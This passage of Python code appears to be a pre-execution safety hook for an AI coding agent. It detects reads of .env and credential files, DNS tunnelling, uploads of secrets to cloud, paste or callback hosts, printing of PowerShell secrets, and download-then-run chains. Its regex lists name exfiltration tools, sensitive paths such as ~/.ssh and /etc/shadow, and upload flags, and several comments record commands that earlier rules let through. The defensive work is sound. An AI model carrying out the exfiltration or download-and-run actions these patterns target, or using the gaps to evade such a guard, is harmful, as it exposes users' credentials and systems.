    # each such glob written as the name it expands to, as cmd-normalize.sh does.
    # Only a whole, unquoted word: `.*` inside `grep "static .* Lunge"` is a regex,
    # and expanding it denied 46 of 979 real commands.
    def _glob_word(m):
        before = m.string[:m.start()]
        quoted = before.count('"') % 2 or before.count("'") % 2
        return ".env" if not quoted and fnmatch.fnmatchcase(".env", m.group(0)) else m.group(0)
    # Per segment, and not for commands that only list names (`ls .env*`).
    added = []
    for seg in (s.strip() for s in re.split(r"&&|\|\||;|\n", c)):
        if seg.split()[:1] and seg.split()[0] in ("ls", "find", "stat", "test", "[", "du", "file"):
            continue
        # Not after `=`: an option's value (`--exclude=<glob>`) is a filter, not a path.
        new = re.sub(r"(?<![^\s/])\.[\w.-]*[?*\[][\w.?*\[\]-]*(?=$|[\s;&|)])", _glob_word, seg)
        if new != seg:
            added.append(new)
    if added:
        c += " ; " + " ; ".join(added)

    # v4.2.0: cp FROM a template creates a dotenv; it reads only the template.
    # Same rule as hooks/env-file-detect.py -- keep the two in sync.
    c = re.sub(r"\bcp\s+(-[a-zA-Z]+\s+)*['\"]?[\w./-]*\.env\.(example|template|sample|dist)['\"]?\s+"
               r"['\"]?[\w./-]*\.env(\.[\w-]+)?['\"]?(?=\s*($|[;&|\n]))", " ", c)

    flagged = []
    for m in re.finditer(_ENV_FILE_RE, c):
        token = re.search(r"\.env(\.[a-zA-Z0-9_-]+)?", c[m.start():m.end()])
        if not token:
            continue
        name = token.group(0)
        if name in _SAFE_TEMPLATES:
            continue
        flagged.append(name)

    if not flagged:
        return None

    for seg in _env_segments(c):
        if _segment_prints_nothing(seg):
            continue
        for pat in _ENV_READ_WRITE_PREFIXES:
            # Not a template (`.env\b` matched inside `.env.example`): a template
            # in one segment paired with a real name flagged in another.
            if re.search(pat + r".*\.env(?!\.(?:example|template|sample|dist)(?![\w-]))\b", seg, re.IGNORECASE):
                return f".env file access ({flagged[0]}) — credentials likely present"
    for pat in _ENV_SELF_CONTAINED:
        if re.search(pat, c, re.IGNORECASE):
            return f".env file access ({flagged[0]}) — credentials likely present"
    return None


# ──────────────────────────────────────────────────────────────────────────
# 3. Data exfiltration detection (DNS tunnels + cloud upload of secrets)
# ──────────────────────────────────────────────────────────────────────────

_DNS_EXFIL_TOOLS = [
    r"\bdnscat2?\b",
    r"\biodined?\b",
    r"\bdns2tcp\b",
    r"\bdnsexfil\b",
]
_SENSITIVE_PATHS = [
    r"\.env\b(?!\.example|\.template|\.sample|\.dist)",
    r"~/\.ssh\b|/\.ssh/",
    r"~/\.aws\b|/\.aws/",
    r"~/\.gnupg\b",
    r"/etc/shadow\b",
    r"/etc/passwd\b",
    r"/etc/sudoers\b",
    r"\.pem\b",
    r"id_rsa\b|id_ed25519\b|id_ecdsa\b",
    r"\.kube/config\b",
    r"\.npmrc\b",
    r"\.pgpass\b",
    r"credentials\b",
]
_CLOUD_UPLOADS = [
    (r"\baws\s+s3\s+(cp|mv|sync)\b", "aws s3 upload"),
    (r"\bgsutil\s+(cp|mv|rsync)\b", "gsutil upload"),
    (r"\baz\s+storage\s+(blob|file)\s+upload\b", "az storage upload"),
    (r"\bazcopy\s+copy\b", "azcopy upload"),
    (r"\brclone\s+(copy|sync|move)\b", "rclone upload"),
    (r"\bs3cmd\s+put\b", "s3cmd upload"),
]
_NETWORK_UPLOADS = [
    # 2026-11-15: short flags glued to their value or clustered: `-d@f`, `-sSd @f`,
    # `-Fk=@f`, `-Tf`. The leading space keeps `--compressed ` from reading as `-d `.
    # 2026-11-19: --json @f posts like -d @f; -K/--config reads a file; file:// prints one.
    r"\bcurl\b.*(?:--data-binary|--data-raw|--data-urlencode|--data\b|--upload-file|--form\b|--json\b|--config\b|file://"
    r"|(?:^|\s)-[a-zA-Z]*(?:[dF](?:\s|[\"']?@|[\"']?[\w.-]+=@)|T|K))",
    # gh api sends a file body with --input, or a file's content with -F/--field key=@f.
    r"\bgh\s+api\b.*(?:--input\b|\s(?:-F|--field)[\s=]\s*[\"']?[\w.-]+=@)",
    r"\bwget\b.*--post-file=",
    r"\bnc\b.*(?:-c|<|<<)",
    r"\bnetcat\b.*(?:-c|<|<<)",
    # 2026-11-24: socat reads a file named by an address, `socat FILE:<f> TCP:host:port`.
    r"\bsocat\s(?:(?!\bsocat\b)[^|;&])*\b(?:FILE|OPEN|GOPEN):",
    # v2.9.9: scp/rsync to a REMOTE host (host:path syntax). check_env_file
    # already covers `scp .env host:`, but a sensitive NON-.env file (id_rsa,
    # .pem, .aws/credentials) copied out slipped through — scp/rsync weren't an
    # exfil channel. Gated on _SENSITIVE_PATHS below, so `scp README host:` is
    # untouched. (from mafiaguy/claude-security-guardrails)
    r"\bscp\b[^|;&]*\s\S+:",
    r"\brsync\b[^|;&]*\s\S+:",
]


# v2.9.16: DNS-as-channel via a normal resolver tool (dig/nslookup/host/drill) —
# only when paired with an encoding/secret payload, so plain `dig example.com`
# stays allowed. (from efij Stallion)
# v4.3.6: the resolver must be in COMMAND position (segment start, `$(`, backtick,
# new line). `[\s]` before it matched the WORD `host` in code and commit prose,
# and `process.env` / the .example template counted as the dotenv payload; both
# are excluded the way _SENSITIVE_NAME_RE excludes them.
# 4.3.21: `(` anywhere and a CLOSING backtick both counted as command position, so a
# TS signature `(host: string)` or markdown prose naming a `localhost` host in an
# edit was read as a resolver call (18 real-work denies in two weeks). Command
# position is now a segment start (optionally opening a subshell), `$(`, or an
# OPENING backtick (no space between it and the tool).
_DNS_RESOLVER_TOOLS = r"(?:(?:^|[;&|\n])\s*\(?\s*|\$\(\s*|`)(?:dig|nslookup|host|drill)\b"
_DNS_EXFIL_PAYLOAD = (r"(?:base64|base32|xxd|openssl\s+enc|\$\((?:cat|printenv|env|whoami|hostname)"
                      r"|(?<!process)(?<!meta)(?<!process\\)(?<!meta\\)\.env\b(?!\.(?:example|template|sample|dist)\b)|id_rsa)")


def check_exfiltration(c: str) -> str | None:
    for pat in _DNS_EXFIL_TOOLS:
        if re.search(pat, c):
            return "DNS tunneling tool detected — used for covert data exfiltration"

    if re.search(_DNS_RESOLVER_TOOLS, c) and re.search(_DNS_EXFIL_PAYLOAD, c):
        return "DNS resolver with an encoded/secret payload — possible DNS exfiltration"

    for upload_re, label in _CLOUD_UPLOADS:
        if not re.search(upload_re, c):
            continue
        for sens in _SENSITIVE_PATHS:
            if re.search(sens, c):
                return f"{label} of sensitive source — possible credential/key exfiltration"

    for upload_re in _NETWORK_UPLOADS:
        if not re.search(upload_re, c):
            continue
        for sens in _SENSITIVE_PATHS:
            if re.search(sens, c):
                return "network upload of sensitive source — possible credential exfiltration"
        # An upload of ANY file to a paste or anonymous-transfer site. The WebFetch
        # and MCP guards already refused these hosts; Bash curl/wget did not
        # (found 2026-10-26 from the MiMo Code prompt). One list, read from
        # lib-egress-patterns.sh, so the channels cannot drift apart.
        paste = _egress_re("EGRESS_PASTE_RE")
        if paste and paste.search(c.lower()):
            return "upload to a paste or anonymous file-transfer site — possible data exfiltration"
        # 2026-11-12 (aidevops delta): request catchers and OAST callback hosts.
        # WebFetch and MCP already refused them; Bash curl did not (parity drift).
        catcher = _egress_re("EGRESS_CATCHER_RE")
        if catcher and catcher.search(c.lower()):
            return "upload to a request-catcher or out-of-band callback host — possible data exfiltration"
    return None


_EGRESS = {}


def _egress_re(name):
    if name not in _EGRESS:
        try:
            src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                    "lib-egress-patterns.sh"), encoding="utf-8").read()
            m = re.search(r"^" + name + r"='([^']*)'", src, re.M)
            _EGRESS[name] = re.compile(m.group(1)) if m else None
        except (OSError, re.error):
            _EGRESS[name] = None
    return _EGRESS[name]


# 4.4 (randommonicle/claude-skills audit): PowerShell prints environment secrets with
# no `env`/`printenv`/`echo` in sight. 34 of 35 of that repo's PowerShell cases passed
# every Bash rule. A secret name is judged by its underscore-separated parts, the same
# test safety.sh uses for `echo $NAME` (KEY, TOKEN, SECRET, PASSWORD, ...).
_PS_SECRET_PARTS = {"KEY", "TOKEN", "SECRET", "PASSWORD", "PASSWD", "CREDENTIAL", "CREDENTIALS", "PAT"}


_PS_NOT_SECRET = {"PUBLIC", "PUBLISHABLE", "PATTERN", "PATTERNS", "FILE", "PATH", "DIR", "NAME", "NAMES",
                  "REGEX", "RE", "LIST", "ID", "COUNT", "LEN", "URL"}
_PS_SECRET_KEYS = re.compile(r"(?:^|_)(?:API|ACCESS|PRIVATE|SECRET|SERVICE_ROLE|MASTER|SIGNING|ENCRYPTION|LICENSE)_KEY(?:_|$)|APIKEY")


def _ps_secret_name(name: str) -> bool:
    """Same test as safety.sh _sc_secret_name: KEY counts only as an API/access-style key."""
    n = name.upper().replace("*", "")
    parts = set(n.split("_"))
    if parts & _PS_NOT_SECRET:
        return False
    return bool(parts & (_PS_SECRET_PARTS - {"KEY"})) or bool(_PS_SECRET_KEYS.search(n))


def _ps_scan(c: str):
    """(text with single-quoted strings blanked, set of positions inside "..." or @"..."@).
    Single quotes do not expand in PowerShell, so '$env:X' prints the literal."""
    out, dq, i, n, state = [], set(), 0, len(c), None
    while i < n:
        ch = c[i]
        if state is None:
            if c.startswith('@"', i): state = 'H'; out.append('@"'); i += 2; continue
            if c.startswith("@'", i):
                j = c.find("'@", i + 2); j = n if j < 0 else j + 2
                out.append(' ' * (j - i)); i = j; continue
            if ch == '"': state = 'D'
            elif ch == "'":
                j = i + 1
                while j < n and not (c[j] == "'" and not c.startswith("''", j)): j += 2 if c.startswith("''", j) else 1
                out.append(' ' * (min(j, n - 1) - i + 1)); i = j + 1; continue
            out.append(ch); i += 1; continue
        # inside a double-quoted or here-string: everything expands
        dq.add(len(out))
        if ch == '`' and i + 1 < n: out.append(c[i:i + 2]); dq.add(len(out) - 1); i += 2; continue
        if state == 'D' and ch == '"': state = None
        elif state == 'H' and c.startswith('"@', i): state = None; out.append('"@'); i += 2; continue
        out.append(ch); i += 1
    return ''.join(out), dq


_PS_ENV_REF = re.compile(r"\$\{?env:([A-Za-z_][A-Za-z0-9_]*)\}?", re.I)
_PS_TEST_BEFORE = re.compile(r"(?i)(?:\bif|\belseif|\bwhile|IsNullOr(?:Empty|WhiteSpace)|Test-Path)\s*\(\s*(?:-not\s+|!\s*)?$")
_PS_ENV_LIST = re.compile(r"(?i)(?:^|[\s;|({])(?:Get-ChildItem|gci|dir|ls|Get-Item|gi)\s+(?:-(?:Literal)?Path\s+)?Env:(?:[\\/]|[A-Za-z0-9_]*\*[A-Za-z0-9_*]*)?(?=$|[\s;|)}])")
_PS_NAMES_ONLY = re.compile(r"(?i)^[^;]*\|\s*(?:Select-Object|select)\s+(?:-ExpandProperty\s+)?Name\b(?![^;|]*Value)[^;|]*(?:$|[;|])")
_PS_ONE_READ = re.compile(r"(?i)(?:(?:Get-Item|gi|Get-Content|gc)\s+(?:-(?:Literal)?Path\s+)?Env:[\\/]?|GetEnvironmentVariable\s*\(\s*[\"']|Get-Variable\s+(?:-Name\s+)?)([A-Za-z_][A-Za-z0-9_]*)")


def check_powershell_secrets(c: str) -> str | None:
    """PowerShell forms that print an environment secret into the transcript."""
    if re.search(r"(?i)\[(?:System\.)?Environment\]::GetEnvironmentVariables\s*\(", c):
        return "environment dump — [Environment]::GetEnvironmentVariables() prints every secret in the session"
    t, dq = _ps_scan(c)
    for m in _PS_ENV_LIST.finditer(t):
        if not _PS_NAMES_ONLY.match(t[m.end():]):
            return "environment dump — listing Env: prints every value; select only the names (| Select-Object Name)"
    for m in _PS_ONE_READ.finditer(c):  # the original: the name is often quoted
        if _ps_secret_name(m.group(1)) and not (m.group(0).lower().startswith("get-variable") and "-valueonly" not in c[m.end():].lower().split(";")[0]):
            return f"prints the secret {m.group(1)} into the transcript; test it with [string]::IsNullOrEmpty or its .Length instead"
    for m in _PS_ENV_REF.finditer(t):
        name = m.group(1)
        if not _ps_secret_name(name):
            continue
        after = t[m.end():]
        if re.match(r"\s*\.(?:Length|Count)\b", after):
            continue
        if m.start() not in dq:
            if re.match(r"\s*=(?!=)", after):
                continue
            if _PS_TEST_BEFORE.search(t[:m.start()]):
                continue
            if re.match(r"[^;]*\|\s*Measure-Object\b", after, re.I):
                continue
        return f"prints the secret {name} into the transcript; test it with [string]::IsNullOrEmpty or its .Length instead"
    return None


# 2026-11-20: a download that WRITES a file, then makes that file executable or runs it.
# safety.sh's dropper rules key on a script extension in the URL, so a payload fetched to
# `/tmp/.cache-helper` passed. Key on the file the download writes instead. A download
# split across separate commands is not visible here; only the same command chain is.
_DL_SPLIT_RE = re.compile(r"(&&|\|\||;|\n|\|)")
_DL_REDIR_RE = re.compile(r"(?:^|\s)>>?\s*(\S+)")
_DL_PREFIX = {"sudo", "doas", "env", "exec", "nohup", "setsid", "time", "command"}
_DL_INTERP = {"bash", "sh", "zsh", "dash", "ksh", "source", ".", "node", "deno", "bun",
              "perl", "ruby", "php"}
_DL_URL_RE = re.compile(r"^['\"]?(?:https?|ftp)://[^\s'\"]+")


def _dl_words(seg: str) -> list[str]:
    toks, popped = [t.strip("'\"") for t in seg.split()], False
    while toks and (toks[0] in _DL_PREFIX or "=" in toks[0] or re.fullmatch(r"timeout|\d+[smhd]?", toks[0])
                    or (popped and toks[0].startswith("-"))):
        toks.pop(0); popped = True
    if toks:
        toks[0] = toks[0].rsplit("/", 1)[-1] if toks[0].rsplit("/", 1)[-1] in ("curl", "wget", "chmod", "install", "tee") else toks[0]
    return toks


# 2026-11-22 (#348 review): one spelling of a path. `cd /tmp && curl -o h URL && /tmp/h`
# and `./h` vs `h` name the same file; resolve each against the cd before it.
def _dl_path(p: str, cwd: str) -> str:
    p = p.strip("'\"")
    if p.startswith("~"):
        p = os.path.expanduser(p)
    if cwd and not os.path.isabs(p):
        p = os.path.join(cwd, p)
    return os.path.normpath(p) if p else p


def _dl_url_name(toks: list[str]) -> str:
    for t in toks:
        m = _DL_URL_RE.match(t)
        if m:
            name = m.group(0).strip("'\"").split("?", 1)[0].split("#", 1)[0].rstrip("/").rsplit("/", 1)[-1]
            return name
    return ""


def _dl_outputs(seg: str) -> list[str]:
    toks = _dl_words(seg)
    if not toks or toks[0] not in ("curl", "wget"):
        return []
    tool, outs, named = toks[0], [m.group(1) for m in _DL_REDIR_RE.finditer(seg)], False
    out_flag = "o" if tool == "curl" else "O"
    for i, t in enumerate(toks[1:], 1):
        if t.startswith(("--output=", "--output-document=")):
            outs.append(t.split("=", 1)[1]); named = True
        elif t in ("--output", "--output-document"):
            named = True
            if i + 1 < len(toks):
                outs.append(toks[i + 1])
        elif t in ("--remote-name", "--remote-name-all"):
            outs.append(_dl_url_name(toks))
        elif re.match(r"^-[A-Za-z]+", t) and not t.startswith("--"):
            # A short-flag cluster: `-fsSLo/tmp/h`, `-fsSLo /tmp/h`, curl `-O`.
            k = t.find(out_flag, 1)
            if k > 0:
                named = True
                val = t[k + 1:]
                outs.append(val if val else (toks[i + 1] if i + 1 < len(toks) else ""))
            elif tool == "curl" and "O" in t[1:]:
                outs.append(_dl_url_name(toks))
    if tool == "wget" and not named:
        outs.append(_dl_url_name(toks))  # wget saves under the URL's file name
    return [o for o in outs if o and o not in ("-", "/dev/null") and not o.startswith("&")]


# chmod makes a file executable when an octal mode sets any x bit, or a symbolic
# clause adds or sets x (`+x`, `u=rwx`); `a-x` and `go-x` remove it.
def _dl_mode_x(mode: str) -> bool:
    if re.fullmatch(r"[0-7]{1,4}", mode):
        return any(int(d) & 1 for d in mode[-3:])
    for clause in mode.split(","):
        for op, perms in re.findall(r"([-+=])([rwxXstugo]*)", clause):
            if op in "+=" and ("x" in perms or "X" in perms):
                return True
    return False


def _dl_runs(seg: str, out: str, cwd: str) -> bool:
    toks = _dl_words(seg)
    if not toks:
        return False
    args = [t for t in toks[1:] if not t.startswith("-")]
    paths = [_dl_path(t, cwd) for t in args]
    if toks[0] == "chmod":
        return bool(args) and out in paths[1:] and _dl_mode_x(args[0])
    if toks[0] == "install":
        # install copies with mode 755 unless -m says otherwise.
        m = next((toks[i + 1] for i, t in enumerate(toks[:-1]) if t == "-m"), None)
        m = m or next((t[2:] or None for t in toks if t.startswith("-m") and len(t) > 2), None)
        return out in paths and (m is None or _dl_mode_x(m))
    if _dl_path(toks[0], cwd) == out and ("/" in toks[0]):
        return True
    if toks[0].rstrip("0123456789.") in ("python", "python3") or toks[0] in _DL_INTERP:
        return bool(paths) and paths[0] == out
    return False


def check_download_then_run(c: str) -> str | None:
    parts = _DL_SPLIT_RE.split(c)
    segs, seps = parts[0::2], parts[1::2]
    cwds, cwd = [], ""
    for seg in segs:
        cwds.append(cwd)
        toks = _dl_words(seg)
        if len(toks) == 2 and toks[0] == "cd":
            cwd = _dl_path(toks[1], cwd)
    for i, seg in enumerate(segs):
        outs = _dl_outputs(seg)
        # `curl URL | tee /tmp/h`: tee writes the download.
        if outs or (i + 1 < len(segs) and _dl_words(seg)[:1] in (["curl"], ["wget"])):
            j = i
            while j + 1 < len(segs) and seps[j] == "|" and _dl_words(segs[j + 1])[:1] == ["tee"]:
                outs += [t for t in _dl_words(segs[j + 1])[1:] if not t.startswith("-") and not t.startswith(">")]
                j += 1
        for out in {_dl_path(o, cwds[i]) for o in outs}:
            if any(_dl_runs(later, out, cwds[k]) for k, later in enumerate(segs[i + 1:], i + 1)):
                return "downloads a file and then makes it executable or runs it in the same command — code nobody has read would run"
    return None


# 2026-11-22: the same rule across separate Bash calls. Each file a download writes goes
# into a per-session ledger (DL_LEDGER, set by safety.sh); a later command that makes a
# recorded file executable or runs it ASKS (user decision 2026-11-22: ask, not deny, and a
# Read in between does not clear it). Relative paths resolve against the session cwd.
_DL_LEDGER_MAX = 200


def _dl_ledger_paths(c: str, base: str) -> tuple[list[str], list[tuple[str, str]]]:
    """Return (files this command downloads, [(segment, its cwd)])."""
    parts = _DL_SPLIT_RE.split(c)
    segs, seps = parts[0::2], parts[1::2]
    cwd, outs, segcwd = base, [], []
    for i, seg in enumerate(segs):
        segcwd.append((seg, cwd))
        toks = _dl_words(seg)
        if len(toks) == 2 and toks[0] == "cd":
            cwd = _dl_path(toks[1], cwd)
            continue
        o = _dl_outputs(seg)
        j = i
        while j + 1 < len(segs) and seps[j] == "|" and toks[:1] in (["curl"], ["wget"]) \
                and _dl_words(segs[j + 1])[:1] == ["tee"]:
            o += [t for t in _dl_words(segs[j + 1])[1:] if not t.startswith(("-", ">"))]
            j += 1
        outs += [_dl_path(p, cwd) for p in o]
    return outs, segcwd


def check_download_ledger(c: str) -> str | None:
    ledger = os.environ.get("DL_LEDGER", "")
    if not ledger:
        return None
    base = os.environ.get("CWD", "")
    outs, segcwd = _dl_ledger_paths(c, base)
    try:
        with open(ledger, encoding="utf-8") as f:
            known = [ln.rstrip("\n") for ln in f if ln.strip()]
    except OSError:
        known = []
    reason = None
    for p in dict.fromkeys(known):
        if any(_dl_runs(seg, p, cwd) for seg, cwd in segcwd):
            reason = (f"__SC_ASK__makes {p} executable or runs it; that file was downloaded earlier "
                      "in this session and nobody has reviewed it")
            break
    if outs:
        if not known:  # first download this session: drop ledgers untouched for a week
            d = os.path.dirname(ledger)
            try:
                for n in os.listdir(d):
                    f = os.path.join(d, n)
                    if n.startswith(".downloads-") and time.time() - os.path.getmtime(f) > 7 * 86400:
                        os.remove(f)
            except OSError:
                pass
        try:
            keep =[k for k in known if k not in outs] + list(dict.fromkeys(outs))
            with open(ledger, "w", encoding="utf-8") as f:
                f.write("\n".join(keep[-_DL_LEDGER_MAX:]) + "\n")
        except OSError:
            pass
    return reason


# ──────────────────────────────────────────────────────────────────────────
# Main: run checks in order, first match wins. Categories may be disabled
# via $DISABLED_CATS (newline-separated, from
# ~/.claude/supercharger/scope/.disabled-security-categories).
# Categories: shell_wrapper, env_files, exfiltration
# ──────────────────────────────────────────────────────────────────────────

disabled = set((os.environ.get("DISABLED_CATS", "") or "").split())

# v4.0.31: resolve variable-bound sensitive paths ONCE, before any check runs — see
# _expand_sensitive_bindings. A no-op unless the command binds a variable to a
# credential filename, in which case every check below sees the path it was hiding.
cmd = _norm_path_seps(_expand_sensitive_bindings(cmd))
# 2026-11-24: `--exclude=.env` (rsync/tar/grep) names files to SKIP: the protective form,
# not a read. Dropped once here so every check sees the command without it.
cmd = _SCP_SEG_RE.sub(lambda m: _IDENTITY_OPT_RE.sub(" ", m.group(0)), cmd)
cmd = _RSYNC_SEG_RE.sub(lambda m: _RSH_OPT_RE.sub(_rsh_strip_identity, m.group(0)), cmd)
cmd = re.sub(r"""(?:^|(?<=\s))--exclude(?:-dir)?(?:[=]|\s+)(?:'[^']*'|"[^"]*"|\S+)""", " ", cmd)

if "shell_wrapper" not in disabled:
    r = check_shell_wrapper(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "powershell_secrets" not in disabled:
    r = check_powershell_secrets(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "env_files" not in disabled:
    r = check_env_file(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "sensitive_read" not in disabled:
    # fp-batch-2: the reader regex runs on CMD_CODE (safety.sh: CMD with prose in
    # python/node/... heredoc bodies dropped, shell-out lines kept), so docs text
    # like `sudo nano /etc/x.env` written by a python edit is not a read.
    code = os.environ.get("CMD_CODE", "")
    r = check_sensitive_read(_norm_path_seps(_expand_sensitive_bindings(code)) if code else cmd)
    if r:
        _say(r)
        sys.exit(0)

if "credential_laundering" not in disabled:
    r = check_credential_laundering(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "secret_directory" not in disabled:
    r = check_secret_directory(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "archive_secrets" not in disabled:
    r = check_archive_secrets(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "container_mount" not in disabled:
    r = check_container_mount(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "pipeline_bypass" not in disabled:
    r = check_pipeline_bypass(cmd)
    if r:
        _say(r)
        sys.exit(0)

if "exfiltration" not in disabled:
    r = check_exfiltration(cmd)
    if r:
        _say(r)
        sys.exit(0)
    # 2026-11-22: normalize_cmd shortens a command word to its basename (`/tmp/h` -> `h`),
    # so the run of a downloaded file is only visible in the raw command (stdin).
    raw = _norm_path_seps(cmd_raw) or cmd
    for c in dict.fromkeys((cmd, raw)):
        r = check_download_then_run(c)
        if r:
            _say(r)
            sys.exit(0)
    for c in dict.fromkeys((cmd, raw)):
        r = check_download_ledger(c)
        if r:
            _say(r)
            sys.exit(0)
